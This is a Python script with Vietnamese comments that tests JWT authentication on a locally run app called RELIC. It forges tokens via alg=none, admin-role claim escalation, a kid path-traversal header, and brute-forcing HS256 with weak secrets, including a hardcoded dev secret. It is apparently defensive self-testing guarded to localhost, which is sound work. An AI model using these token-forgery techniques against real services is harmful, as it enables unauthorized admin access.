#!/usr/bin/env python3
"""auth_attack.py — kiem thu xac thuc JWT cua RELIC cuc bo.

LOCAL-ONLY: chi tro vao RELIC chay tren may cua BAN (local Docker).
KHONG tro vao VPS / VNPay that / host ban khong so huu.

Xac minh tu SecurityConfig.java + JwtTokenService.java:
  - HS256, issuer 'relic-backend', subject = UUID, claim 'email', claim 'roles' (list).
  - Decoder: NimbusJwtDecoder.withSecretKey(...).macAlgorithm(HS256) + validate issuer.
  - Role -> authority qua claim 'roles' (prefix ROLE_).

Cac doan tan cong:
  1) alg=none            -> decoder HS256 phai tu choi.
  2) Leo thang claim     -> them roles=[ADMIN] roi ky bang secret SAI -> phai 401.
  3) kid traversal       -> them header kid='../../...' -> decoder bo qua kid (secret key) -> 401.
  4) Brute HS256         -> thu danh sach secret yeu, GOM secret dev that trong application.yml:
                            'relic-dev-only-hs256-secret-change-this-before-deploy-2026'.
GHI CHU: guard fail-fast cua JWT CHI kich hoat tren profile prod/staging
(SecurityConfig.isDeployProfile). Local chay voi secret dev -> vi vay entry
brute 'secret dev' moi co y nghia: no cho thay vi sao PHAI override tren prod.

Diem [!]: bat ky token gia nao lam GET /api/v1/auth/me tra 200,
hoac mo duoc endpoint admin (GET /api/v1/orders/admin) ma khong co quyen that.
"""
from __future__ import annotations

import argparse
import base64
import json
import time
import uuid

import jwt as pyjwt
import requests

from _guard import DEFAULT_BACKEND, print_banner, require_localhost

TIMEOUT = 8
ISSUER = "relic-backend"

# Secret dev MAC DINH trong backend/src/main/resources/application.yml (va SecurityConfig
# .DEV_DEFAULT_JWT_SECRET). Local dung chinh secret nay -> entry quan trong nhat trong brute.
DEV_DEFAULT_SECRET = "relic-dev-only-hs256-secret-change-this-before-deploy-2026"

WEAK_SECRETS = [
    DEV_DEFAULT_SECRET,
    "secret", "changeme", "password", "relic", "relic-secret",
    "your-256-bit-secret", "supersecretkey", "jwt-secret",
    "0" * 32, "a" * 32,
]

ME = "/api/v1/auth/me"
ADMIN = "/api/v1/orders/admin"


def _b64url(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode("ascii")


def forged_claims(subject: str | None = None, roles=None) -> dict:
    now = int(time.time())
    return {
        "iss": ISSUER,
        "sub": subject or str(uuid.uuid4()),
        "email": "attacker@relic.local",
        "roles": roles or ["CUSTOMER", "ADMIN"],
        "iat": now,
        "exp": now + 3600,
    }


def call(base: str, path: str, token: str) -> int:
    try:
        r = requests.get(base + path, headers={"Authorization": f"Bearer {token}"},
                         timeout=TIMEOUT)
        return r.status_code
    except requests.RequestException as exc:
        return f"ERR:{type(exc).__name__}"


def check(base: str, name: str, token: str) -> int:
    """Tra ve 1 neu token gia duoc chap nhan (van de)."""
    me = call(base, ME, token)
    adm = call(base, ADMIN, token)
    bypass = me == 200 or adm == 200
    tag = "[!]" if bypass else "[+]"
    verdict = "CHAP NHAN token gia!" if bypass else "bi tu choi"
    print(f"{tag} {name}: /me={me} /orders/admin={adm} -> {verdict}")
    return 1 if bypass else 0


def alg_none_token(subject: str) -> str:
    header = _b64url(json.dumps({"alg": "none", "typ": "JWT"}).encode())
    payload = _b64url(json.dumps(forged_claims(subject)).encode())
    return f"{header}.{payload}."


def main() -> int:
    parser = argparse.ArgumentParser(description="RELIC JWT auth attack (localhost only)")
    parser.add_argument("--base-url", default=DEFAULT_BACKEND)
    parser.add_argument("--customer-token", default=None,
                        help="(Khuyen nghi) 1 bearer CUSTOMER that de lay subject UUID hop le "
                             "va de phan biet 200 that voi bypass")
    args = parser.parse_args()

    print_banner()
    base = require_localhost(args.base_url)
    print(f"[i] Target: {base}")
    print("[i] GHI CHU: fail-fast JWT chi bat tren prod/staging; local xai secret dev "
          "-> vi vay 'brute secret dev' la phep thu co y nghia.\n")

    subject = str(uuid.uuid4())
    if args.customer_token:
        try:
            claims = pyjwt.decode(args.customer_token, options={"verify_signature": False})
            subject = claims.get("sub", subject)
            print(f"[i] Dung subject tu token that: {subject}\n")
        except pyjwt.PyJWTError:
            print("[i] Khong doc duoc customer-token, dung subject ngau nhien.\n")

    issues = 0

    # 1) alg=none
    issues += check(base, "alg=none", alg_none_token(subject))

    # 2) Leo thang claim: them ADMIN, ky bang secret SAI.
    forged = pyjwt.encode(forged_claims(subject, ["CUSTOMER", "ADMIN"]),
                          "wrong-signing-secret-not-the-real-one", algorithm="HS256")
    issues += check(base, "Leo thang claim roles=[ADMIN] (ky sai)", forged)

    # 3) kid traversal: them header kid doc hiem; secret-key decoder bo qua kid.
    forged_kid = pyjwt.encode(
        forged_claims(subject, ["CUSTOMER", "ADMIN"]),
        "wrong-signing-secret-not-the-real-one", algorithm="HS256",
        headers={"kid": "../../../../dev/null"})
    issues += check(base, "kid traversal", forged_kid)

    # 4) Brute HS256 over weak-secret list (gom secret dev that).
    print("\n[i] Brute HS256 (danh sach secret yeu, gom secret dev that):")
    brute_hit = False
    for secret in WEAK_SECRETS:
        token = pyjwt.encode(forged_claims(subject, ["CUSTOMER", "ADMIN"]),
                             secret, algorithm="HS256")
        me = call(base, ME, token)
        adm = call(base, ADMIN, token)
        if me == 200 or adm == 200:
            brute_hit = True
            label = "SECRET DEV MAC DINH" if secret == DEV_DEFAULT_SECRET else "secret yeu"
            print(f"  [!] Ky duoc bang {label}: '{secret[:24]}...' -> /me={me} /admin={adm}")
    if brute_hit:
        issues += 1
        print("  [!] Mot secret trong danh sach ky duoc token hop le.")
        print("      Tren LOCAL dieu nay la BINH THUONG (dung secret dev de demo).")
        print("      Rui ro thuc: neu deploy ma quen override RELIC_JWT_SECRET.")
        print("      SecurityConfig fail-fast CHI chan dieu nay tren prod/staging.")
    else:
        print("  [+] Khong secret yeu nao ky duoc token duoc chap nhan "
              "(backend dang xai secret ngoai danh sach).")

    print()
    if issues:
        print("[!] Co loi bypass hoac local dang dung secret dev (xem ghi chu tren).")
        return 1
    print("[+] alg=none, leo thang claim, kid traversal deu bi tu choi; "
          "khong secret yeu nao qua duoc.")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
